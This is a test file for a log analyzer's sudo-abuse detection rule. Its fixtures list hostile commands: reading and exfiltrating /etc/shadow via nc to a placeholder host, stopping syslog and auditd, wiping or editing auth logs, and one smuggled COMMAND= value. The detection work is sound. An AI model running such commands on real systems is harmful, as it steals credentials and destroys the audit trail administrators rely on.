// The sudo-abuse rule: wrong passwords, refused commands and risky commands
// through sudo, and how much worse they are in a session that started with a
// suspicious login. Lookalikes and limits included.

import assert from 'node:assert/strict';
import { test } from 'node:test';
import { createEngine } from '../src/core/engine.js';
import { risksOf } from '../src/core/sudo-risk.js';
import { describe } from '../src/report.js';

/** @typedef {import('../src/types.js').AuthEvent} AuthEvent */
/** @typedef {import('../src/types.js').AnalyzerOptions} AnalyzerOptions */

const T0 = Date.UTC(2026, 8, 7, 12);
const MIN = 60_000;
const DAY = 24 * 60 * MIN;
const HOME = '10.0.1.5';
const AWAY = '198.51.100.7';
let line = 0;
/** Times are in minutes. */
const base = (/** @type {number} */ min, /** @type {string} */ user, host = 'web01') => ({ time: T0 + min * MIN, host, pid: null, line: ++line, user });
/** @returns {AuthEvent} */
const ran = (/** @type {number} */ min, /** @type {string} */ user, command = '/usr/bin/id', host = 'web01') => ({ type: 'sudo', ...base(min, user, host), command });
/** @returns {AuthEvent} */
const wrong = (/** @type {number} */ min, /** @type {string} */ user, count = 3, command = '/usr/bin/id', host = 'web01') =>
  ({ type: 'sudo-refused', ...base(min, user, host), action: 'wrong-password', count, command });
/** @returns {AuthEvent} */
const refused = (/** @type {number} */ min, /** @type {string} */ user, command = '/usr/bin/id', host = 'web01') =>
  ({ type: 'sudo-refused', ...base(min, user, host), action: 'not-allowed', count: 1, command });
/** @returns {AuthEvent} */
const login = (/** @type {number} */ min, /** @type {string} */ user, ip = HOME, pid = 20) =>
  ({ type: 'success', ...base(min, user), pid, ip, method: 'password', count: 1 });
/** @returns {AuthEvent} */
const logout = (/** @type {number} */ min, /** @type {string} */ user, pid = 20) => ({ type: 'logout', ...base(min, user), pid });
/** @returns {AuthEvent} */
const guess = (/** @type {number} */ min, /** @type {string} */ user, ip = AWAY, count = 8) =>
  ({ type: 'failure', ...base(min, user), pid: 19, ip, invalidUser: false, method: 'password', count });
const breakIn = (/** @type {number} */ min, /** @type {string} */ user, ip = AWAY) => [guess(min, user, ip), login(min + 1, user, ip)];

/**
 * The rule's findings, loosely typed.
 * @param {AuthEvent[]} events
 * @param {AnalyzerOptions} [options]
 * @returns {any[]}
 */
function found(events, options = {}) {
  const engine = createEngine(options);
  for (const e of events) engine.push(e);
  return engine.findings().filter((f) => f.rule === 'sudo-abuse');
}
const brief = (/** @type {AuthEvent[]} */ events, options = {}) => found(events, options).map((f) => `${f.severity} ${f.kind} ${f.user} ${f.ip} ${f.count}`);

// --- Wrong passwords ---

test('six wrong passwords are medium, and the finding grows with the next ones', () => {
  const events = [login(0, 'bob'), wrong(1, 'bob'), wrong(2, 'bob'), wrong(3, 'bob', 1, '/usr/bin/su')];
  assert.deepEqual(brief(events.slice(0, 2)), [], 'one refused sudo is someone mistyping');
  assert.deepEqual(brief([...events.slice(0, 2), wrong(2, 'bob', 2)]), [], 'five');
  assert.deepEqual(found(events), [{
    rule: 'sudo-abuse', severity: 'medium', kind: 'wrong-password', ip: HOME, time: T0 + MIN, until: T0 + 3 * MIN, user: 'bob', host: 'web01',
    count: 7, commands: ['/usr/bin/id', '/usr/bin/su'], risks: [], sessionIps: [HOME], suspectLogin: null, ranAfter: null,
  }]);
});

test('wrong passwords add up per user and server, while each comes within the window of the one before', () => {
  assert.deepEqual(brief([wrong(0, 'bob'), wrong(10, 'bob')]), ['medium wrong-password bob null 6']);
  assert.deepEqual(brief([wrong(0, 'bob'), wrong(10.1, 'bob')]), []);
  assert.deepEqual(brief([wrong(0, 'bob'), wrong(1, 'carol')]), []);
  assert.deepEqual(brief([wrong(0, 'bob'), wrong(1, 'bob', 3, 'x', 'db01')]), []);
  assert.deepEqual(brief([wrong(0, 'bob', 6), wrong(20, 'bob', 6)]).length, 2, 'later ones are another finding');
  assert.deepEqual(brief([wrong(20, 'bob'), wrong(0, 'bob')]), [], 'a clock far back starts anew');
  const [back] = found([wrong(5, 'bob'), wrong(0, 'bob')]);
  assert.deepEqual([back.time, back.until], [T0, T0 + 5 * MIN], 'lines slightly out of order');
});

test('a command run right after the wrong passwords is noted: the last guess may have been right', () => {
  const guesses = [wrong(0, 'bob'), wrong(1, 'bob')];
  const [f] = found([...guesses, ran(2, 'bob', '/usr/bin/ls'), ran(3, 'bob', '/usr/bin/su')]);
  assert.deepEqual([f.severity, f.ranAfter], ['medium', { time: T0 + 2 * MIN, command: '/usr/bin/ls' }], 'the first one');
  assert.equal(found([...guesses, ran(12, 'bob')])[0].ranAfter, null, 'too late');
  assert.equal(found([...guesses, ran(2, 'carol')])[0].ranAfter, null, 'someone else');
  assert.deepEqual(found([wrong(0, 'bob'), ran(1, 'bob')]), [], 'a typo, then the right password');
});

// --- Refused commands ---

test('a command sudo refused is low, and repeats are one finding', () => {
  assert.deepEqual(brief([login(0, 'bob'), refused(1, 'bob'), refused(5, 'bob'), refused(14, 'bob', '/usr/bin/su')]), [`low not-allowed bob ${HOME} 3`]);
  assert.deepEqual(brief([refused(1, 'www-data')]), ['low not-allowed www-data null 1'], 'no SSH session');
});

// --- Risky commands ---

test('reading password hashes, stopping the logging and destroying logs are risky', () => {
  for (const [command, risk] of [
    ['/usr/bin/cat /etc/shadow', 'credentials'], ['/usr/bin/cp /etc/shadow- /tmp/x', 'credentials'], ['/usr/bin/tail -n 5 /etc/gshadow', 'credentials'],
    ['/usr/bin/dd if=/etc/shadow of=/tmp/x', 'credentials'], ['/bin/sh -c "cat /etc/shadow|nc 192.0.2.1 80"', 'credentials'], ['sudoedit /etc/shadow', 'credentials'],
    ['/usr/bin/getent shadow root', 'credentials'], ['/usr/sbin/unshadow /etc/passwd x', 'credentials'],
    ...['syslog', 'syslogd', 'syslog-ng'].map((s) => [`/usr/bin/systemctl stop ${s}`, 'logging']),
    ...['kill auditd', 'killall auditd', 'apt-get remove auditd'].map((c) => [`/usr/bin/${c}`, 'logging']),
    ['/usr/bin/systemctl stop rsyslog', 'logging'], ['/usr/bin/systemctl disable --now auditd.service', 'logging'], ['/usr/bin/systemctl mask systemd-journald.socket', 'logging'],
    ['/usr/sbin/service rsyslog stop', 'logging'], ['/etc/init.d/rsyslog stop', 'logging'], ['/usr/bin/pkill -9 rsyslogd', 'logging'], ['/usr/bin/apt-get purge -y auditd', 'logging'],
    ['/usr/sbin/auditctl -e 0', 'logging'], ['/usr/sbin/auditctl -e0', 'logging'], ['/usr/sbin/auditctl -D', 'logging'],
    ['/usr/bin/rm -f /var/log/auth.log', 'logs'], ['/usr/bin/shred -u /var/log/secure', 'logs'], ['/usr/bin/truncate -s 0 /var/log/wtmp', 'logs'],
    ['/usr/bin/rm -rf /var/log', 'logs'], ['/usr/bin/rm -rf /var/log/', 'logs'], ['/usr/bin/rm -rf /var/log/audit/audit.log.1', 'logs'], ['/usr/bin/rm /var/log/auth.log.2.gz', 'logs'],
    ['/usr/bin/sed -i /198.51.100.7/d /var/log/auth.log', 'logs'], ['/usr/bin/cp /dev/null /var/log/btmp', 'logs'], ['/usr/bin/tee /var/log/auth.log', 'logs'],
    ['/bin/bash -c echo > /var/log/auth.log', 'logs'], ['/bin/bash -c >/var/log/lastlog', 'logs'], ['/usr/bin/find /var/log/journal -type f -delete', 'logs'],
    ['/usr/bin/dd if=/dev/zero of=/var/log/syslog', 'logs'], [`/bin/sh -c 'true > "/var/log/syslog"'`, 'logs'], ['/usr/bin/sed -i.bak d /var/log/syslog', 'logs'], ['/usr/bin/sed --in-place=.bak d /var/log/syslog', 'logs'],
    ['/usr/bin/unlink /var/log/wtmp', 'logs'], ['/usr/bin/ln -sf /dev/null /var/log/auth.log', 'logs'], ['/usr/bin/mv /var/log/messages /tmp', 'logs'],
  ]) assert.deepEqual(risksOf(command), [risk], command);
  assert.deepEqual(risksOf('/bin/sh -c systemctl stop rsyslog; rm /var/log/auth.log; cat /etc/shadow'), ['credentials', 'logging', 'logs']);
});

test('everyday admin commands are not', () => {
  for (const command of [
    '/usr/bin/id', '', 'list', '/usr/bin/apt-get upgrade', '/usr/bin/su -', '/usr/sbin/visudo', '/usr/bin/passwd bob', '/usr/bin/cat /etc/passwd',
    '/usr/bin/ls -l /etc/shadow', '/usr/bin/stat /etc/shadow', '/usr/bin/cat /etc/shadowsocks/config.json', '/usr/bin/cat /srv/etc/shadow', '/usr/bin/man shadow', '/usr/bin/getent passwd',
    '/usr/bin/systemctl restart rsyslog', '/usr/bin/systemctl status auditd', '/usr/bin/systemctl stop nginx', '/usr/bin/pkill -HUP rsyslogd', '/usr/bin/apt-get install rsyslog',
    ...['-SIGHUP', '-1', '-s HUP', '-s SIGHUP'].map((s) => `/usr/bin/pkill ${s} rsyslogd`), '/usr/bin/systemctl stop rsyslog.servicefoo',
    '/usr/sbin/auditctl -l', '/usr/sbin/auditctl -e 1',
    '/usr/bin/tail -f /var/log/auth.log', '/usr/bin/grep sshd /var/log/auth.log', '/usr/bin/rm /var/log/nginx/access.log.1', '/usr/bin/rm /srv/var/log/auth.log', '/usr/bin/rm /var/log/authority',
    '/usr/bin/dd if=/var/log/auth.log of=/tmp/copy', '/usr/bin/tee --append /var/log/auth.log', '/usr/bin/tee -a /var/log/auth.log', '/bin/bash -c echo x >> /var/log/auth.log', '/usr/bin/sed -n 1p /var/log/auth.log', '/usr/bin/cp /var/log/auth.log /tmp', '/usr/bin/journalctl --vacuum-time=7d',
  ]) assert.deepEqual(risksOf(command), [], command);
});

test('a directory name made to look like the command hides nothing', () => {
  // sudo writes PWD= before COMMAND=, and the parser stops at the first one.
  assert.deepEqual(risksOf('/usr/bin/ls ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow'), ['credentials']);
});

test('a risky command is low in an ordinary session', () => {
  const [f, ...more] = found([login(0, 'dave'), ran(1, 'dave'), ran(2, 'dave', '/usr/bin/cat /etc/shadow'), ran(3, 'dave', '/usr/bin/systemctl stop rsyslog'), ran(4, 'dave')]);
  assert.deepEqual(more, []);
  assert.deepEqual([f.severity, f.kind, f.ip, f.count, f.risks, f.commands, f.until],
    ['low', 'risky-command', HOME, 2, ['credentials', 'logging'], ['/usr/bin/cat /etc/shadow', '/usr/bin/systemctl stop rsyslog'], T0 + 3 * MIN]);
});

// --- The session's login ---

test('in a session that broke in, any of the three is high, from the first', () => {
  for (const [event, kind] of /** @type {const} */ ([[wrong(3, 'bob', 1), 'wrong-password'], [refused(3, 'bob'), 'not-allowed'], [ran(3, 'bob', '/usr/bin/cat /etc/shadow'), 'risky-command']])) {
    const [f] = found([...breakIn(0, 'bob'), event]);
    assert.deepEqual([f.severity, f.kind, f.ip, f.suspectLogin], ['high', kind, AWAY, { time: T0 + MIN, ip: AWAY, rule: 'possible-breach', breach: true }]);
  }
  assert.deepEqual(brief([...breakIn(0, 'bob'), ran(3, 'bob')]), [], 'an ordinary command is not a finding');
});

test('only the session matters: not one that ended, nor another user, nor the user\'s own at the same time', () => {
  assert.deepEqual(brief([...breakIn(0, 'bob'), logout(2, 'bob'), refused(3, 'bob')]), ['low not-allowed bob null 1']);
  assert.deepEqual(brief([...breakIn(0, 'bob'), login(2, 'carol', HOME, 30), refused(3, 'carol')]), [`low not-allowed carol ${HOME} 1`]);
  assert.deepEqual(brief([...breakIn(0, 'bob'), login(2, 'bob', HOME, 30), refused(3, 'bob')]), [`high not-allowed bob ${AWAY} 1`], 'both open: it may be either');
  const [two] = found([login(0, 'bob', HOME, 30), login(1, 'bob', '10.0.1.6', 31), refused(3, 'bob')]);
  assert.deepEqual([two.ip, two.sessionIps], [null, [HOME, '10.0.1.6']]);
});

test('a session from a network new for the user makes it medium, and a later break-in high', () => {
  const start = [login(0, 'bob'), logout(5, 'bob')];
  const away = login(2 * 1440, 'bob', AWAY, 21);
  const [f] = found([...start, away, refused(2 * 1440 + 1, 'bob')]);
  assert.deepEqual([f.severity, f.ip, f.suspectLogin], ['medium', AWAY, { time: T0 + 2 * DAY, ip: AWAY, rule: 'new-source', breach: false }]);
  assert.deepEqual(brief([...start, away, wrong(2 * 1440 + 1, 'bob', 1)]), [`medium wrong-password bob ${AWAY} 1`]);
  const internal = login(2 * 1440, 'bob', '10.9.9.9', 21);
  assert.deepEqual(brief([...start, internal, refused(2 * 1440 + 1, 'bob')]), ['low not-allowed bob 10.9.9.9 1'], 'a low finding is no reason');
  const other = '203.0.113.9';
  assert.deepEqual(brief([...start, away, refused(2 * 1440 + 1, 'bob'), ...breakIn(2 * 1440 + 2, 'bob', other), refused(2 * 1440 + 4, 'bob')]), [`high not-allowed bob ${other} 2`]);
});

test('of several suspicious sessions the one that broke in counts, whichever came first', () => {
  const known = [login(0, 'bob'), logout(5, 'bob')];
  const [fresh, other] = ['203.0.113.9', '192.0.2.9'];
  const suspicious = login(2 * 1440 + 1, 'bob', fresh, 21);
  const broke = [guess(2 * 1440, 'bob', other), login(2 * 1440 + 1, 'bob', other, 22)];
  for (const events of [[...broke, suspicious], [suspicious, ...broke]]) {
    const sorted = [...known, ...events].sort((a, b) => a.time - b.time);
    assert.deepEqual(brief([...sorted, refused(2 * 1440 + 2, 'bob')]), [`high not-allowed bob ${other} 1`]);
  }
  // The same address again: the break-in isn't forgotten for a later, cleaner login; a later break-in replaces it.
  const again = [...breakIn(0, 'bob'), logout(2, 'bob'), ...breakIn(100, 'bob')];
  assert.equal(found([...again, refused(103, 'bob')])[0].suspectLogin.time, T0 + 101 * MIN);
  assert.equal(found([...breakIn(0, 'bob'), logout(2, 'bob'), login(200, 'bob', AWAY), refused(201, 'bob')])[0].severity, 'high');
});

test('every change to a finding is passed on, for live alerts', () => {
  /** @type {string[]} */
  const seen = [];
  const engine = createEngine({}, { onFinding: (f, isNew) => { if (f.rule === 'sudo-abuse') seen.push(`${isNew} ${f.count} ${f.ranAfter?.command}`); } });
  for (const e of [wrong(0, 'bob'), wrong(1, 'bob'), wrong(2, 'bob'), ran(3, 'bob')]) {
    engine.push(e);
    engine.flush();
  }
  assert.deepEqual(seen, ['true 6 undefined', 'false 9 undefined', 'false 9 /usr/bin/id']);
});

test('a finding never gets milder', () => {
  const events = [...breakIn(0, 'bob'), refused(2, 'bob'), logout(3, 'bob'), login(4, 'bob', HOME, 30), refused(5, 'bob')];
  assert.deepEqual(brief(events), [`high not-allowed bob ${AWAY} 2`]);
});

test('a break-in from any address of an IPv6 /64 counts for the others', () => {
  assert.deepEqual(brief([guess(0, 'bob', '2001:db8:1:1::1'), login(1, 'bob', '2001:db8:1:1::2'), refused(2, 'bob')]), ['high not-allowed bob 2001:db8:1:1::2 1']);
});

// --- Settings and limits ---

test('it can be tuned, switched off, and told to leave an account alone', () => {
  const events = [wrong(0, 'bob'), refused(1, 'nagios'), ran(2, 'dave', '/usr/bin/cat /etc/shadow')];
  assert.deepEqual(brief(events), ['low not-allowed nagios null 1', 'low risky-command dave null 1']);
  assert.deepEqual(brief(events, { sudoAbuse: { wrongPasswords: 3, ignoreUsers: ['nagios'] } }), ['medium wrong-password bob null 3', 'low risky-command dave null 1']);
  assert.deepEqual(brief([wrong(0, 'bob'), wrong(2, 'bob')], { sudoAbuse: { windowMs: MIN } }), []);
  assert.deepEqual(brief(events, { sudoAbuse: { enabled: false } }), []);
});

test('what a finding quotes is bounded', () => {
  const [f] = found(Array.from({ length: 30 }, (_, i) => refused(i / 10, 'bob', `${i} ${'x'.repeat(5000)}`)));
  assert.equal(f.count, 30);
  assert.equal(f.commands.length, 5);
  assert.ok(f.commands.every((/** @type {string} */ c) => c.length === 201 && c.endsWith('…')), 'cut to 200 characters');
  const [exact] = found([refused(0, 'bob', 'y'.repeat(200))]);
  assert.deepEqual(exact.commands, ['y'.repeat(200)]);
  const [none] = found([refused(0, 'bob', '')]);
  assert.deepEqual(none.commands, []);
  const sessions = Array.from({ length: 30 }, (_, i) => login(0, 'bob', `10.0.3.${i}`, 100 + i));
  assert.equal(found([...sessions, refused(1, 'bob')])[0].sessionIps.length, 10);
});

test('state is capped, and forgotten with time', () => {
  const maxKeys = 50;
  const engine = createEngine({ limits: { maxKeys, memoryMs: DAY } });
  const size = () => engine.size()['sudo-abuse'].keys;
  for (let i = 0; i < 500; i++) {
    engine.push(wrong(0, `user${i}`, 1));
    for (const e of breakIn(0, `user${i}`, `203.0.113.${i % 250}`)) engine.push(e);
  }
  assert.equal(size(), 2 * maxKeys);
  assert.equal(engine.size()['sudo-abuse'].entries, maxKeys, 'one command each');
  assert.ok(engine.health.evicted['sudo-abuse: suspicious logins'] > 0);
  assert.ok(engine.health.evicted['sudo-abuse: runs of refusals'] > 0);
  engine.advance(T0 + 2 * 60 * MIN);
  assert.equal(size(), maxKeys, 'runs end with the window');
  engine.advance(T0 + 2 * DAY);
  assert.equal(size(), 0);
});

// --- What the report says ---

test('the report says what happened, from where, and why it is suspicious', () => {
  const text = (/** @type {AuthEvent[]} */ ...events) => describe(found(events)[0]);
  assert.deepEqual(text(login(0, 'bob'), wrong(1, 'bob'), wrong(2, 'bob'), ran(3, 'bob', '/usr/bin/su')), [
    'bob gave sudo 6 wrong passwords over 1m',
    'for: /usr/bin/id',
    `in a session from ${HOME}`,
    'then ran through sudo at 2026-09-07 12:03:00: /usr/bin/su',
  ]);
  assert.equal(text(...breakIn(0, 'bob'), wrong(2, 'bob'))[0], 'bob gave sudo 3 wrong passwords');
  assert.deepEqual(text(refused(1, 'www-data', '')), ['sudo refused www-data once: not allowed', 'www-data had no SSH session open']);
  assert.deepEqual(text(...breakIn(0, 'bob'), refused(2, 'bob'), refused(3, 'bob', '/usr/bin/su')), [
    'sudo refused bob 2 times: not allowed', 'for: /usr/bin/id', 'for: /usr/bin/su', `in a session from ${AWAY}`, `bob was broken into from ${AWAY} at 2026-09-07 12:01:00`,
  ]);
  assert.deepEqual(text(login(0, 'dave'), ran(1, 'dave', '/usr/bin/cat /etc/shadow'), ran(1, 'dave', '/usr/bin/rm /var/log/auth.log'), ran(1, 'dave', '/usr/bin/systemctl stop rsyslog')), [
    'dave ran 3 risky commands through sudo: password hashes, logging stopped, logs removed or changed',
    'ran: /usr/bin/cat /etc/shadow', 'ran: /usr/bin/rm /var/log/auth.log', 'ran: /usr/bin/systemctl stop rsyslog', `in a session from ${HOME}`,
  ]);
  const away = describe(found([login(0, 'bob'), logout(5, 'bob'), login(2 * 1440, 'bob', AWAY, 21), ran(2 * 1440 + 1, 'bob', '/usr/bin/cat /etc/shadow')])[0]);
  assert.deepEqual(away.at(-1), `the session began with a suspicious login (new source) at 2026-09-09 12:00:00`);
});
